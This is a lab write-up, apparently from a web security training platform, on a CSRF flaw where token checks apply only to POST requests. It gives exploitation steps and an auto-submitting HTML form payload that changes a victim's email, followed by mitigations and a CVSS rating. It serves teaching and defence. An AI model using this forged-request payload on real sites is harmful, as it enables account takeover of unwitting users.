# Lab: CSRF where token validation depends on request method

## Description

The application is vulnerable to **Cross-Site Request Forgery (CSRF)** because CSRF token validation is enforced only for **POST** requests. The application incorrectly allows the same state-changing action to be performed using a **GET** request without validating the CSRF token.

An attacker can exploit this inconsistency by crafting a malicious request that changes a victim's email address while they are authenticated.

---

## Steps to Exploit

1. Log in using the provided credentials.
2. Navigate to **My Account** and intercept the email change request using Burp Suite.
3. Change the request method from **POST** to **GET**.
4. Remove the `csrf` parameter from the request.
5. Verify that the email address is successfully updated.
6. Generate a CSRF Proof of Concept (PoC) using the modified GET request.
7. Deliver the exploit to the victim and verify that the lab is solved.

---

## Proof of Concept

### CSRF Payload

```html
<html>
  <body>
    <form action="https://LAB-ID.web-security-academy.net/my-account/change-email" method="GET">
      <input type="hidden" name="email" value="attacker@example.com">
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

The forged GET request changes the victim's email address without requiring a valid CSRF token.

![CSRF PoC](img/test_and_deliver_exploit.png)

Successful delivery of the exploit completes the lab.

![Lab Solved](img/success.png)

---

## Impact

* Unauthorized modification of user account information.
* Bypass of CSRF protection through an alternative request method.
* Execution of authenticated actions without user consent.
* Potential account compromise if email recovery mechanisms are abused.

---

## Mitigation / Remediation

1. Enforce CSRF token validation for **all** state-changing HTTP methods.
2. Reject state-changing operations performed via **GET** requests.
3. Validate the `Origin` and `Referer` headers where appropriate.
4. Configure session cookies with the `SameSite` attribute (`Lax` or `Strict`).
5. Require re-authentication for sensitive account changes.

---

## CVSS Score

**CVSS v3.1 Score:** **6.5 (Medium)**

**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N`

### CVSS Justification

**Attack Vector:** Network (Exploitable remotely through a malicious webpage)

**Attack Complexity:** Low (Requires only a crafted GET request)

**Privileges Required:** None (The attacker does not require authentication)

**User Interaction:** Required (The victim must visit the malicious webpage while authenticated)

**Scope:** Unchanged (Impact remains within the vulnerable application)

**Confidentiality Impact:** None (No unauthorized disclosure of sensitive information)

**Integrity Impact:** High (Allows unauthorized modification of user account information)

**Availability Impact:** None (No service disruption observed)
